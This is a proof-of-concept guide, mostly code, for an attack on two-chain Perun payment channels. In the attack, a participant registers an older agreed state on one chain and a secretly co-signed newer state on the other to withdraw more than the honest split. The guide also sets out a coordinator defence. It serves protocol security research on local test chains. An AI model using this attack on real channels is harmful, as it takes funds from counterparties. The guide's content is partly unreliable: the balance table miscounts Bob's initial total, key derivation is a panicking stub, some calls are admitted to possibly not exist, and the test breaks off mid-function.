# Multi-Ledger Divergent-Settlement Attack — PoC Implementation Guide

This document describes everything required to build a standalone proof-of-concept (PoC)
of the multi-ledger divergent-settlement attack against a Perun state channel, and the
coordinator mechanism that prevents it.  The PoC targets two independent Hardhat EVM
chains and uses the go-perun framework as the client library.

---

## Table of Contents

1. [Background](#1-background)
2. [Attack Model](#2-attack-model)
3. [Coordinator Protection Model](#3-coordinator-protection-model)
4. [Prerequisites](#4-prerequisites)
5. [Project Layout](#5-project-layout)
6. [Chain Setup (Hardhat)](#6-chain-setup-hardhat)
7. [Contract Requirements](#7-contract-requirements)
8. [Go Module & Dependencies](#8-go-module--dependencies)
9. [Go Implementation](#9-go-implementation)
   - 9.1 [Chain client helpers](#91-chain-client-helpers)
   - 9.2 [Asset & Adjudicator wrappers](#92-asset--adjudicator-wrappers)
   - 9.3 [Participant setup](#93-participant-setup)
   - 9.4 [Coordinator setup](#94-coordinator-setup)
   - 9.5 [Helper: buildSecretSignedReq](#95-helper-buildsecretreq)
   - 9.6 [Attack test (no coordinator)](#96-attack-test-no-coordinator)
   - 9.7 [Coordinator test (attack prevented)](#97-coordinator-test-attack-prevented)
10. [Running the PoC](#10-running-the-poc)
11. [Expected Output](#11-expected-output)
12. [Key Invariants Summary](#12-key-invariants-summary)

---

## 1. Background

A **multi-ledger channel** is a Perun payment channel whose assets live on two separate
EVM chains.  Each chain hosts its own `Adjudicator.sol` and `AssetHolder.sol` instance.

```
Chain A (port 8545)                  Chain B (port 8546)
─────────────────────────────────    ─────────────────────────────────
Adjudicator_A  AssetHolderETH_A      Adjudicator_B  AssetHolderETH_B
      │  Asset1 (ETH on chain A)            │  Asset2 (ETH on chain B)
      └──────────────── multi-ledger channel (logical) ──────────────┘
                         Alice ←——————→ Bob
```

Both chains maintain completely independent dispute windows.  This independence is the
root cause of the attack.

---

## 2. Attack Model

### Balance setup

| Version | Alice A1 | Bob A1 | Alice A2 | Bob A2 | Bob total |
|---------|----------|--------|----------|--------|-----------|
| v0 (init) | 10 | 0 | 0 | 10 | 10+10 = 20 |
| v1 (agreed) | 5 | 5 | 3 | 7 | 5+7 = 12 |
| v2 (secret) | 1 | 9 | 5 | 5 | 9+5 = 14 |
| **Attack (v2 on A1, v1 on A2)** | **1** | **9** | **3** | **7** | **9+7 = 16** |

Bob profits **+4** above the honest v1 baseline by exploiting the divergence.

### Attack steps

```
Time ──────────────────────────────────────────────────────────►

t0   Alice & Bob agree on v1 off-chain (Update flow).
     Test fabricates v2 with both sigs, but NEVER delivers it to Alice.
     Alice's local machine stays at v1.

t1   [ATTACK 1] Bob calls Adjudicator_B.register(v1).
     Chain B dispute window opens.

t2   Challenge window expires on Chain B (v1 frozen there).

t3   [ATTACK 2] Bob calls Adjudicator_A.register(v2).
     Chain A had no prior state → accepted (v2 > nothing).
     Chain A dispute window opens at v2.

t4   Challenge window expires on Chain A (v2 frozen there).

t5   Bob withdraws from Adjudicator_A using v2 → gets 9 ETH (Asset1).
     Bob withdraws from Adjudicator_B using v1 → gets 7 ETH (Asset2).
     Alice gets 1+3 = 4 instead of 5+3 = 8.   ← attack succeeded.
```

### Why it works without a coordinator

The two `Adjudicator` contracts have no communication channel.  Once Chain B's window
closes nobody can update it.  Chain A accepts v2 because v2 > any version on Chain A
(which is none).  There is no global synchronisation enforcing a single canonical state.

---

## 3. Coordinator Protection Model

A **trusted third party (TTP) coordinator** C is designated in the channel parameters
at open time.  The phase lifecycle for a coordinated multi-ledger channel becomes:

```
register()   ──► DISPUTE      (any participant, per chain, challenge window opens)
[timeout]    ──► FROZEN       (window expires, chain locally finalised — no more
                               register() calls that increase version accepted)
coordinate() ──► COORDINATED  (coordinator C ONLY, after ALL chains are frozen,
                               fans out atomically to every chain)
conclude()   ──► CONCLUDED    (any participant, funds released)
```

Key contract invariants enforced by `Adjudicator.sol`:

1. `coordinate()` is only accepted **after** the dispute timeout has elapsed
   (`"refutation timeout not passed"`).
2. `coordinate()` requires the channel to already be in DISPUTE phase
   (`"channel not registered"`).
3. Once COORDINATED, further `register()` calls are **rejected**
   (`"channel already coordinated"`).
4. `coordinate()` requires a valid coordinator signature (`coordSigs[0]`) over the
   state being coordinated, verifying that C chose this version intentionally.

The coordinator's protection logic:
```
For each chain i:
    subscribe to on-chain events for channel ID
    wait until RegisteredEvent(version=Vᵢ) arrives AND Vᵢ.timeout.IsElapsed()

canonical_version = max(V₁, V₂, …)     // highest version across all chains

For all chains (concurrently, via multi.Coordinator.Coordinate):
    coordinate(canonical_version)        // fans out, atomic-or-fail
```

If the coordinator acts before Bob can register v2 on Chain A (after Chain B's window
closes), Chain A is sealed at v1.  Bob's subsequent `register(v2)` is rejected.

---

## 4. Prerequisites

### System tools

| Tool | Version | Purpose |
|------|---------|---------|
| Go | ≥ 1.22 | PoC implementation |
| Node.js | ≥ 18 | Hardhat |
| npm / yarn | any | Hardhat packages |
| Hardhat | ≥ 2.22 | Two local EVM chains |
| abigen | same as go-ethereum | Generate Go contract bindings |
| make | any | Build convenience |

### Go packages (direct imports)

```
perun.network/go-perun                       (core framework — this repo)
perun.network/perun-eth-backend              (Ethereum adjudicator/funder/wallet)
github.com/ethereum/go-ethereum              (ethclient, keystore, accounts)
github.com/stretchr/testify                  (assertions)
polycry.pt/poly-go                           (sync primitives used by go-perun)
```

### Solidity contracts required

The `Adjudicator.sol` deployed on both chains must support the `coordinate()` entry
point.  This is the **Perun Coordinator-Adjudicator** variant.  Source lives in the
`perun-contracts` repository (branch `coordinator`); the relevant interface is:

```solidity
interface IAdjudicator {
    // Standard dispute registration — accepts higher versions.
    function register(
        Channel.Params calldata params,
        Channel.SignedState calldata state,
        Channel.SignedState[] calldata subStates
    ) external;

    // Coordinator-only finalisation after dispute timeout.
    // coordSigs[i] = coordinator.sign(keccak256(abi.encode(state_i)))
    function coordinate(
        Channel.Params calldata params,
        Channel.SignedState calldata state,
        Channel.SignedState[] calldata subStates,
        bytes[] calldata coordSigs
    ) external;

    function conclude(
        Channel.Params calldata params,
        Channel.State calldata state,
        Channel.SignedState[] calldata subStates
    ) external;
}
```

The **Coordinator address** is encoded into `Channel.Params.coordinator` when the
channel is proposed.  The contract verifies `ECDSA.recover(stateHash, coordSigs[0]) ==
params.coordinator` inside `coordinate()`.

---

## 5. Project Layout

```
multiledger-attack-poc/
├── hardhat/
│   ├── hardhat.config.js          # two network definitions
│   ├── contracts/
│   │   ├── Adjudicator.sol        # coordinator-enabled adjudicator
│   │   └── AssetHolderETH.sol
│   ├── scripts/
│   │   └── deploy.js              # deploys to both chains, writes addresses.json
│   └── addresses.json             # filled by deploy.js (gitignored)
│
├── poc/
│   ├── main_test.go               # test entry points
│   ├── setup.go                   # chain clients, accounts, contract bindings
│   ├── multiledger.go             # MultiLedgerSetup builder
│   ├── coordinator.go             # coordinator watch-loop
│   ├── attack_test.go             # TestAttackNoCoordinator
│   └── coordinate_test.go         # TestAttackWithCoordinator
│
├── go.mod
└── go.sum
```

---

## 6. Chain Setup (Hardhat)

### `hardhat/hardhat.config.js`

```javascript
require("@nomicfoundation/hardhat-toolbox");

module.exports = {
  solidity: "0.8.26",
  networks: {
    chainA: {
      url: "http://127.0.0.1:8545",
      chainId: 1337,
      accounts: {
        mnemonic: "test test test test test test test test test test test junk",
        count: 5,          // accounts[0]=deployer, [1]=alice, [2]=bob, [3]=charlie(coordinator)
      },
    },
    chainB: {
      url: "http://127.0.0.1:8546",
      chainId: 1338,
      accounts: {
        mnemonic: "test test test test test test test test test test test junk",
        count: 5,
      },
    },
  },
};
```

Start both chains in separate terminals:

```bash
# Terminal 1 — Chain A
npx hardhat node --port 8545

# Terminal 2 — Chain B
npx hardhat node --port 8546
```

### `hardhat/scripts/deploy.js`

```javascript
const { ethers } = require("hardhat");
const fs = require("fs");

async function deployTo(network) {
  const Adj = await ethers.getContractFactory("Adjudicator");
  const adj = await Adj.deploy();
  await adj.waitForDeployment();

  const Asset = await ethers.getContractFactory("AssetHolderETH");
  const asset = await Asset.deploy(await adj.getAddress());
  await asset.waitForDeployment();

  return {
    adjudicator: await adj.getAddress(),
    assetHolder: await asset.getAddress(),
  };
}

async function main() {
  const chainA = await deployTo("chainA");
  const chainB = await deployTo("chainB");
  const addrs = { chainA, chainB };
  fs.writeFileSync("addresses.json", JSON.stringify(addrs, null, 2));
  console.log("Deployed:", addrs);
}

main().catch(console.error);
```

Deploy:

```bash
cd hardhat
npx hardhat run scripts/deploy.js --network chainA   # deploys Adj+Asset on A
npx hardhat run scripts/deploy.js --network chainB   # deploys Adj+Asset on B
# Both addresses written to addresses.json
```

### Mining blocks during tests

Both Hardhat nodes expose the `hardhat_mine` JSON-RPC method.  Use it after registering
a dispute to advance past the challenge window:

```go
// mineBlocks advances chain by n blocks.
func mineBlocks(ctx context.Context, rpcURL string, n int) error {
    client, err := rpc.DialContext(ctx, rpcURL)
    if err != nil {
        return err
    }
    defer client.Close()
    return client.CallContext(ctx, nil, "hardhat_mine",
        hexutil.EncodeUint64(uint64(n)))
}
```

---

## 7. Contract Requirements

### Channel.Params encoding of the coordinator

The go-perun `channel.Params` struct has a `Coordinator` field:

```go
// channel/params.go
type Params struct {
    ChallengeDuration uint64
    Parts             []map[wallet.BackendID]wallet.Address
    App               AppID
    Nonce             Nonce
    Coordinator       map[wallet.BackendID]wallet.Address  // nil = no coordinator
    // ...
}
```

`channel.IsCoordinated(params.Coordinator)` returns true when this field is non-nil.

On the Solidity side the coordinator address is stored in `params.coordinator` (a plain
`address`).  The eth backend encodes this from the `wallet.Address` in the map.

### `coordinate()` signature check (Solidity)

```solidity
function coordinate(
    Channel.Params calldata params,
    Channel.SignedState calldata state,
    Channel.SignedState[] calldata subStates,
    bytes[] calldata coordSigs           // coordSigs[0] = coordinator sig over stateHash
) external {
    require(
        block.number > disputes[channelID].timeout,
        "refutation timeout not passed"
    );
    require(
        disputes[channelID].phase == Phase.DISPUTE,
        "channel not in dispute phase"
    );
    bytes32 stateHash = _hashState(params, state.state);
    address recovered = ECDSA.recover(stateHash, coordSigs[0]);
    require(recovered == params.coordinator, "invalid coordinator signature");
    // ... accept higher/equal version, transition to COORDINATED
    disputes[channelID].phase = Phase.COORDINATED;
}
```

### `register()` guard against post-coordination submission

```solidity
function register(...) external {
    require(
        disputes[channelID].phase != Phase.COORDINATED,
        "channel already coordinated"
    );
    // ... normal dispute logic
}
```

---

## 8. Go Module & Dependencies

### `go.mod`

```
module github.com/your-org/multiledger-attack-poc

go 1.22

require (
    perun.network/go-perun              v0.11.0   // or your local replace directive
    perun.network/perun-eth-backend     v0.10.0
    github.com/ethereum/go-ethereum     v1.14.8
    github.com/stretchr/testify         v1.9.0
    polycry.pt/poly-go                  v0.0.0-...
)

// Point at local go-perun if working from source:
// replace perun.network/go-perun => ../go-perun
```

### Backend registration (`poc/init_test.go`)

```go
package poc_test

import (
    // Side-effect import registers the sim channel/wallet backend under ID 0.
    // Replace with your eth backend's init package when using real chains.
    _ "perun.network/go-perun/backend/sim"
    ethbackend "perun.network/perun-eth-backend"
)

func init() {
    // Register the Ethereum backend under BackendID 1.
    // The eth backend's init() calls channel.SetBackend and wallet.SetBackend.
    ethbackend.Register(1)
}
```

---

## 9. Go Implementation

### 9.1 Chain client helpers

```go
// poc/setup.go
package poc

import (
    "context"
    "crypto/ecdsa"
    "math/big"

    "github.com/ethereum/go-ethereum/accounts/abi/bind"
    "github.com/ethereum/go-ethereum/common"
    "github.com/ethereum/go-ethereum/crypto"
    "github.com/ethereum/go-ethereum/ethclient"
    "github.com/ethereum/go-ethereum/rpc"
    "github.com/ethereum/go-ethereum/common/hexutil"
)

// ChainConfig holds all chain-specific handles.
type ChainConfig struct {
    RPC        string          // "http://127.0.0.1:8545"
    ChainID    *big.Int        // big.NewInt(1337)
    Client     *ethclient.Client
    AdjAddr    common.Address  // deployed Adjudicator address
    AssetAddr  common.Address  // deployed AssetHolderETH address
}

// NewChainConfig dials an ethclient and returns a ChainConfig.
func NewChainConfig(rpcURL string, chainID int64, adjAddr, assetAddr string) (*ChainConfig, error) {
    c, err := ethclient.Dial(rpcURL)
    if err != nil {
        return nil, err
    }
    return &ChainConfig{
        RPC:       rpcURL,
        ChainID:   big.NewInt(chainID),
        Client:    c,
        AdjAddr:   common.HexToAddress(adjAddr),
        AssetAddr: common.HexToAddress(assetAddr),
    }, nil
}

// Auth returns a TransactOpts for the given private key on this chain.
func (cc *ChainConfig) Auth(key *ecdsa.PrivateKey) *bind.TransactOpts {
    auth, _ := bind.NewKeyedTransactorWithChainID(key, cc.ChainID)
    return auth
}

// MineBlocks advances the chain by n blocks using hardhat_mine.
func MineBlocks(ctx context.Context, rpcURL string, n uint64) error {
    c, err := rpc.DialContext(ctx, rpcURL)
    if err != nil {
        return err
    }
    defer c.Close()
    return c.CallContext(ctx, nil, "hardhat_mine", hexutil.EncodeUint64(n))
}

// DeriveKey returns a deterministic key from the standard Hardhat mnemonic for
// account index i.  Matches the keys Hardhat pre-funds.
//
// In practice: load keys from the mnemonic using go-ethereum/accounts/hdwallet.
func DeriveKey(mnemonic string, index uint32) (*ecdsa.PrivateKey, error) {
    // Use github.com/ethereum/go-ethereum/accounts/hdwallet or similar.
    // Shown here as a stub — fill with your preferred HD wallet derivation.
    panic("implement with hdwallet.NewFromMnemonic + hdwallet.Derive")
}
```

### 9.2 Asset & Adjudicator wrappers

```go
// poc/multiledger.go
package poc

import (
    "perun.network/go-perun/channel"
    "perun.network/go-perun/channel/multi"
    "perun.network/go-perun/wallet"
)

// EthLedgerBackendID implements multi.LedgerBackendID for a specific chain.
type EthLedgerBackendID struct {
    backendID uint32     // go-perun backend ID (e.g. 1 for eth-backend)
    chainID   string     // hex or decimal chain ID used as LedgerID map key
}

func (id EthLedgerBackendID) BackendID() uint32 { return id.backendID }
func (id EthLedgerBackendID) LedgerID() multi.LedgerID {
    return EthLedgerID(id.chainID)
}

// EthLedgerID implements multi.LedgerID.
type EthLedgerID string

func (id EthLedgerID) MapKey() multi.LedgerIDMapKey {
    return multi.LedgerIDMapKey(id)
}

// EthMultiAsset wraps an ETH asset address with its ledger identity.
type EthMultiAsset struct {
    id      EthLedgerBackendID
    address []byte  // contract address bytes
}

func NewEthMultiAsset(id EthLedgerBackendID, addr []byte) *EthMultiAsset {
    return &EthMultiAsset{id: id, address: addr}
}

func (a *EthMultiAsset) LedgerBackendID() multi.LedgerBackendID { return a.id }
func (a *EthMultiAsset) Address() []byte                         { return a.address }
func (a *EthMultiAsset) Equal(b channel.Asset) bool {
    bm, ok := b.(*EthMultiAsset)
    return ok && string(a.address) == string(bm.address) &&
        a.id.chainID == bm.id.chainID
}
func (a *EthMultiAsset) MarshalBinary() ([]byte, error)   { return a.address, nil }
func (a *EthMultiAsset) UnmarshalBinary(data []byte) error {
    a.address = data; return nil
}
```

The eth backend exposes concrete types.  Wire them in like this:

```go
// poc/setup.go (continued)

import (
    ethadj   "perun.network/perun-eth-backend/adjudicator"
    ethfund  "perun.network/perun-eth-backend/funder"
    ethwallet "perun.network/perun-eth-backend/wallet"
    // contract bindings generated by abigen from Adjudicator.sol / AssetHolderETH.sol
    adj_binding   "github.com/your-org/multiledger-attack-poc/bindings/adjudicator"
    asset_binding "github.com/your-org/multiledger-attack-poc/bindings/assetholder"

    "perun.network/go-perun/channel/multi"
)

// NewEthAdjudicator returns a per-chain adjudicator backed by a real on-chain contract.
// acc is the participant's wallet account for transaction signing.
func NewEthAdjudicator(cc *ChainConfig, acc *ethwallet.Account) channel.Adjudicator {
    return ethadj.NewAdjudicator(
        acc,
        cc.Client,
        cc.AdjAddr,
        cc.ChainID,
    )
}

// NewEthCoordinator returns a per-chain CoordinatorSubscriber.
// The coordinator service calls coordinate() through this handle.
func NewEthCoordinator(cc *ChainConfig, coordAcc *ethwallet.Account) channel.CoordinatorSubscriber {
    return ethadj.NewCoordinatorAdjudicator(
        coordAcc,
        cc.Client,
        cc.AdjAddr,
        cc.ChainID,
    )
}

// NewEthFunder returns a per-chain funder.
func NewEthFunder(cc *ChainConfig, acc *ethwallet.Account) channel.Funder {
    return ethfund.NewFunder(
        cc.Client,
        cc.ChainID,
        acc,
        cc.AssetAddr,
    )
}
```

> **Note**: The exact constructor names for `ethadj.NewAdjudicator` and
> `ethfund.NewFunder` depend on the version of `perun-eth-backend` you are using.
> Consult that package's godoc or examples.  The pattern shown here matches the
> `perun-eth-backend v0.10` API.

### 9.3 Participant setup

```go
// poc/setup.go (continued)

import (
    "perun.network/go-perun/channel/multi"
    "perun.network/go-perun/client"
    "perun.network/go-perun/wallet"
    "perun.network/go-perun/watcher/local"
    "perun.network/go-perun/wire"
    wiretest "perun.network/go-perun/wire/test"
    ethwallet "perun.network/perun-eth-backend/wallet"
)

// Participant bundles everything a channel participant needs.
type Participant struct {
    Client   *client.Client
    Account  *ethwallet.Account
    Wallet   *ethwallet.Wallet
    WireAddr map[wallet.BackendID]wire.Address

    // Per-chain adjudicators for direct on-chain calls (used in attack steps).
    AdjA channel.Adjudicator  // Chain A
    AdjB channel.Adjudicator  // Chain B

    // Per-chain balance readers for assertions.
    BalA BalanceReader
    BalB BalanceReader
}

type BalanceReader interface {
    Balance() *big.Int
}

func NewParticipant(
    t *testing.T,
    key *ecdsa.PrivateKey,
    bus wire.Bus,
    chainA, chainB *ChainConfig,
    ethBackendID wallet.BackendID,
) *Participant {
    t.Helper()

    w := ethwallet.NewWallet()
    acc := w.ImportAccount(key)

    // Per-chain adjudicators.
    adjA := NewEthAdjudicator(chainA, acc)
    adjB := NewEthAdjudicator(chainB, acc)

    // Multi-ledger adjudicator fans out to both chains.
    mAdj := multi.NewAdjudicator()
    mAdj.RegisterAdjudicator(EthLedgerBackendID{ethBackendID, chainA.ChainID.String()}, adjA)
    mAdj.RegisterAdjudicator(EthLedgerBackendID{ethBackendID, chainB.ChainID.String()}, adjB)

    // Multi-ledger funder fans out funding to both chains.
    mFund := multi.NewFunder()
    mFund.RegisterFunder(EthLedgerBackendID{ethBackendID, chainA.ChainID.String()},
        NewEthFunder(chainA, acc))
    mFund.RegisterFunder(EthLedgerBackendID{ethBackendID, chainB.ChainID.String()},
        NewEthFunder(chainB, acc))

    watcher, err := local.NewWatcher(mAdj)
    require.NoError(t, err)

    wireAddr := wiretest.NewRandomAddressesMap(rng, 1)
    c, err := client.New(
        wireAddr[0],
        bus,
        mFund,
        mAdj,
        map[wallet.BackendID]wallet.Wallet{ethBackendID: w},
        watcher,
    )
    require.NoError(t, err)

    return &Participant{
        Client:  c,
        Account: acc,
        Wallet:  w,
        WireAddr: wireAddr[0],
        AdjA:   adjA,
        AdjB:   adjB,
    }
}
```

### 9.4 Coordinator setup

The coordinator is NOT a `client.Client` — it is a standalone service that:

1. Subscribes to both chains for the channel ID.
2. Waits until both chains have a `RegisteredEvent` whose timeout has elapsed.
3. Calls `multi.Coordinator.Coordinate` (fans out to both chains concurrently).

```go
// poc/coordinator.go
package poc

import (
    "context"
    "fmt"

    "perun.network/go-perun/channel"
    "perun.network/go-perun/channel/multi"
    "perun.network/go-perun/wallet"
    ethwallet "perun.network/perun-eth-backend/wallet"
)

// CoordinatorService watches a channel across two chains and calls coordinate()
// once both dispute windows have elapsed.
type CoordinatorService struct {
    account  *ethwallet.Account
    coordA   channel.CoordinatorSubscriber // Chain A handle
    coordB   channel.CoordinatorSubscriber // Chain B handle
    multiCoord *multi.Coordinator
    backendID  wallet.BackendID
}

func NewCoordinatorService(
    key *ecdsa.PrivateKey,
    chainA, chainB *ChainConfig,
    ethBackendID wallet.BackendID,
) *CoordinatorService {
    w := ethwallet.NewWallet()
    acc := w.ImportAccount(key)

    coordA := NewEthCoordinator(chainA, acc)
    coordB := NewEthCoordinator(chainB, acc)

    mc := multi.NewCoordinator()
    mc.RegisterCoordinator(EthLedgerBackendID{ethBackendID, chainA.ChainID.String()}, coordA)
    mc.RegisterCoordinator(EthLedgerBackendID{ethBackendID, chainB.ChainID.String()}, coordB)

    return &CoordinatorService{
        account:    acc,
        coordA:     coordA,
        coordB:     coordB,
        multiCoord: mc,
        backendID:  ethBackendID,
    }
}

// WatchAndCoordinate subscribes to both chains for chID and calls coordinate()
// as soon as BOTH chains have a frozen RegisteredEvent.
// It returns after a successful coordinate() call.
func (cs *CoordinatorService) WatchAndCoordinate(ctx context.Context, chID channel.ID) error {
    // Subscribe to both chains simultaneously.
    subA, err := cs.coordA.Subscribe(ctx, chID)
    if err != nil {
        return fmt.Errorf("subscribe chain A: %w", err)
    }
    defer subA.Close()

    subB, err := cs.coordB.Subscribe(ctx, chID)
    if err != nil {
        return fmt.Errorf("subscribe chain B: %w", err)
    }
    defer subB.Close()

    // Collect the latest RegisteredEvent from each chain.
    type result struct {
        event *channel.RegisteredEvent
        err   error
    }
    waitChain := func(sub channel.AdjudicatorSubscription) <-chan result {
        ch := make(chan result, 1)
        go func() {
            for e := sub.Next(); e != nil; e = sub.Next() {
                if re, ok := e.(*channel.RegisteredEvent); ok {
                    // Wait for the dispute window to elapse on this chain.
                    if err := re.TimeoutV.Wait(ctx); err != nil {
                        ch <- result{err: err}
                        return
                    }
                    ch <- result{event: re}
                    return
                }
            }
            ch <- result{err: sub.Err()}
        }()
        return ch
    }

    rA := waitChain(subA)
    rB := waitChain(subB)

    var evA, evB *channel.RegisteredEvent
    for evA == nil || evB == nil {
        select {
        case r := <-rA:
            if r.err != nil {
                return fmt.Errorf("chain A subscription: %w", r.err)
            }
            evA = r.event
        case r := <-rB:
            if r.err != nil {
                return fmt.Errorf("chain B subscription: %w", r.err)
            }
            evB = r.event
        case <-ctx.Done():
            return ctx.Err()
        }
    }

    // Select the highest-version canonical state.
    canonical := evA
    if evB.VersionV > evA.VersionV {
        canonical = evB
    }

    // Build the AdjudicatorReq from the canonical RegisteredEvent.
    req := channel.AdjudicatorReq{
        Params: canonical.State.Params(),  // requires State to carry Params, or pass separately
        Acc:    map[wallet.BackendID]wallet.Account{cs.backendID: cs.account},
        Tx: channel.Transaction{
            State: canonical.State,
            Sigs:  canonical.Sigs,
        },
        Idx: 0, // coordinator uses index 0 by convention
    }

    // Build coordinator signature over the state.
    coordSig, err := channel.Sign(cs.account, canonical.State, cs.backendID)
    if err != nil {
        return fmt.Errorf("signing canonical state: %w", err)
    }

    return cs.multiCoord.Coordinate(ctx, req, nil, []wallet.Sig{coordSig})
}
```

> **Note**: The `canonical.State.Params()` call above depends on your eth-backend's
> `RegisteredEvent` implementation carrying the full `channel.Params`.  In practice you
> will either store Params separately (from the channel proposal) or reconstruct them
> from the on-chain event.  Pass Params explicitly to `WatchAndCoordinate` in a
> production implementation.

### 9.5 Helper: buildSecretReq

This replicates `client/test/multiledger_attack_coordinate.go:buildSecretSignedReq`
exactly.  Do not use the `Update` flow — that would give Alice a v2 copy.

```go
// poc/attack_test.go
package poc_test

import (
    "fmt"

    "perun.network/go-perun/channel"
    "perun.network/go-perun/wallet"
)

// buildSecretSignedReq fabricates a fully-signed AdjudicatorReq at
// baseReq.Tx.State.Version+1 with newBalances, signed by ALL accs.
// Alice's client never receives this state; the Update flow is bypassed.
// idx selects which participant's account / index populates the request.
func buildSecretSignedReq(
    baseReq channel.AdjudicatorReq,
    newBalances channel.Balances,
    accs []wallet.Account,
    bID wallet.BackendID,
    idx channel.Index,
) (channel.AdjudicatorReq, error) {
    s := baseReq.Tx.State.Clone()
    s.Version = baseReq.Tx.State.Version + 1
    s.Balances = newBalances

    sigs := make([]wallet.Sig, len(accs))
    for i, a := range accs {
        sig, err := channel.Sign(a, s, bID)
        if err != nil {
            return channel.AdjudicatorReq{}, fmt.Errorf("signing party %d: %w", i, err)
        }
        sigs[i] = sig
    }
    return channel.AdjudicatorReq{
        Params: baseReq.Params,
        Acc:    map[wallet.BackendID]wallet.Account{bID: accs[idx]},
        Tx:     channel.Transaction{State: s, Sigs: sigs},
        Idx:    idx,
    }, nil
}
```

### 9.6 Attack test (no coordinator)

```go
// poc/attack_test.go (continued)
package poc_test

import (
    "context"
    "math/big"
    "testing"
    "time"

    "github.com/stretchr/testify/assert"
    "github.com/stretchr/testify/require"

    "perun.network/go-perun/channel"
    "perun.network/go-perun/client"
    "perun.network/go-perun/wallet"
    "perun.network/go-perun/wire"
)

const (
    challengeDurationBlocks = 3  // Challenge window in blocks.  Must mine >3 blocks to expire.
    ethBackendID            = wallet.BackendID(1)
    hardhatMnmemonic        = "test test test test test test test test test test test junk"
)

var (
    initBals = channel.Balances{
        {big.NewInt(10), big.NewInt(0)}, // Asset1: Alice 10, Bob 0
        {big.NewInt(0), big.NewInt(10)}, // Asset2: Alice 0,  Bob 10
    }
    v1Bals = channel.Balances{
        {big.NewInt(5), big.NewInt(5)},  // Asset1: Alice 5, Bob 5
        {big.NewInt(3), big.NewInt(7)},  // Asset2: Alice 3, Bob 7
    }
    v2Bals = channel.Balances{
        {big.NewInt(1), big.NewInt(9)},  // Asset1: Alice 1, Bob 9
        {big.NewInt(5), big.NewInt(5)},  // Asset2: Alice 5, Bob 5
    }
)

func TestAttackNoCoordinator(t *testing.T) {
    ctx, cancel := context.WithTimeout(context.Background(), 120*time.Second)
    defer cancel()
    require := require.New(t)
    assert := assert.New(t)

    // ── Setup ────────────────────────────────────────────────────────────────
    chainA, chainB := loadChains(t) // reads addresses.json, dials ethclient
    bus := wire.NewLocalBus()

    aliceKey, _ := DeriveKey(hardhatMnmemonic, 1)
    bobKey, _   := DeriveKey(hardhatMnmemonic, 2)

    alice := NewParticipant(t, aliceKey, bus, chainA, chainB, ethBackendID)
    bob   := NewParticipant(t, bobKey,   bus, chainA, chainB, ethBackendID)

    asset1 := NewEthMultiAsset(
        EthLedgerBackendID{ethBackendID, chainA.ChainID.String()},
        chainA.AssetAddr.Bytes(),
    )
    asset2 := NewEthMultiAsset(
        EthLedgerBackendID{ethBackendID, chainB.ChainID.String()},
        chainB.AssetAddr.Bytes(),
    )

    // ── Open channel WITHOUT coordinator ─────────────────────────────────────
    parts := []map[wallet.BackendID]wire.Address{alice.WireAddr, bob.WireAddr}
    initAlloc := channel.NewAllocation(2, []wallet.BackendID{ethBackendID}, asset1, asset2)
    initAlloc.Balances = initBals

    prop, err := client.NewLedgerChannelProposal(
        challengeDurationBlocks,
        alice.Account.Address(),
        initAlloc,
        parts,
        // NO client.WithCoordinator(...)
    )
    require.NoError(err)

    channels := make(chan *client.Channel, 1)
    errs     := make(chan error, 2)

    go alice.Client.Handle(
        AlwaysRejectChannelHandler(ctx, errs),
        AlwaysAcceptUpdateHandler(ctx, errs),
    )
    go bob.Client.Handle(
        AlwaysAcceptChannelHandler(ctx, bob.Account.Address(), channels, errs),
        AlwaysAcceptUpdateHandler(ctx, errs),
    )

    chAliceBob, err := alice.Client.ProposeChannel(ctx, prop)
    require.NoError(err)
    var chBobAlice *client.Channel
    select {
    case chBobAlice = <-channels:
    case err := <-errs:
        t.Fatalf("channel open error: %v", err)
    }

    // ── Legitimate Update to v1 ───────────────────────────────────────────────
    done := make(chan struct{}, 1)
    chBobAlice.OnUpdate(func(_, _ *channel.State) { done <- struct{}{} })

    require.NoError(chAliceBob.Update(ctx, func(s *channel.State) {
        s.Balances = v1Bals
    }))
    <-done

    // Extract v1 requests.
    v1ReqAlice := client.NewTestChannel(chAliceBob).AdjudicatorReq()
    v1ReqBob   := client.NewTestChannel(chBobAlice).AdjudicatorReq()

    // Fabricate SECRET v2 — Alice never sees it.
    accs := []wallet.Account{alice.Account, bob.Account}
    v2ReqBob, err   := buildSecretSignedReq(v1ReqBob,   v2Bals, accs, ethBackendID, 1)
    require.NoError(err)
    v2ReqAlice, err := buildSecretSignedReq(v1ReqAlice, v2Bals, accs, ethBackendID, 0)
    require.NoError(err)

    chID := chAliceBob.ID()

    // ── ATTACK STEP 1: Bob registers v1 on Chain B ───────────────────────────
    require.NoError(bob.AdjB.Register(ctx, v1ReqBob, nil))

    // Wait for Chain B v1 event + mine blocks to expire challenge window.
    subB, err := bob.AdjB.Subscribe(ctx, chID)
    require.NoError(err)
    e := subB.Next()
    require.IsType(&channel.RegisteredEvent{}, e)
    require.NoError(MineBlocks(ctx, chainB.RPC, challengeDurationBlocks+1))
    require.NoError(e.(*channel.RegisteredEvent).TimeoutV.Wait(ctx))
    require.NoError(subB.Close())

    // ── ATTACK STEP 2: Bob reveals secret v2 on Chain A ─────────────────────
    require.NoError(bob.AdjA.Register(ctx, v2ReqBob, nil))

    subA, err := bob.AdjA.Subscribe(ctx, chID)
    require.NoError(err)
    e = subA.Next()
    require.IsType(&channel.RegisteredEvent{}, e)
    require.NoError(MineBlocks(ctx, chainA.RPC, challengeDurationBlocks+1))
    require.NoError(e.(*channel.RegisteredEvent).TimeoutV.Wait(ctx))
    require.NoError(subA.Close())

    // ── Withdraw from each chain using the locally registered state ───────────
    require.NoError(bob.AdjA.Withdraw(ctx, v2ReqBob,   nil))  // v2 on Chain A
    require.NoError(alice.AdjA.Withdraw(ctx, v2ReqAlice, nil))
    require.NoError(bob.AdjB.Withdraw(ctx, v1ReqBob,   nil))  // v1 on Chain B
    require.NoError(alice.AdjB.Withdraw(ctx, v1ReqAlice, nil))

    _ = chAliceBob.Close()
    _ = chBobAlice.Close()

    // ── Assert attack succeeded (divergent outcome) ───────────────────────────
    // Asset1 from v2: Bob received 9, Alice received 1.
    // Asset2 from v1: Bob received 7, Alice received 3.
    // Bob total delta: (9-0) + (7-10) = +6 (from init).
    // Honest v1 total delta for Bob would be: (5-0) + (7-10) = +2.
    bobBalA1 := bob.BalA.Balance()
    bobBalA2 := bob.BalB.Balance()
    assert.Equal(0, bobBalA1.Cmp(big.NewInt(9)), "Bob Asset1 should be 9 (v2)")
    assert.Equal(0, bobBalA2.Cmp(big.NewInt(7)), "Bob Asset2 should be 7 (v1)")

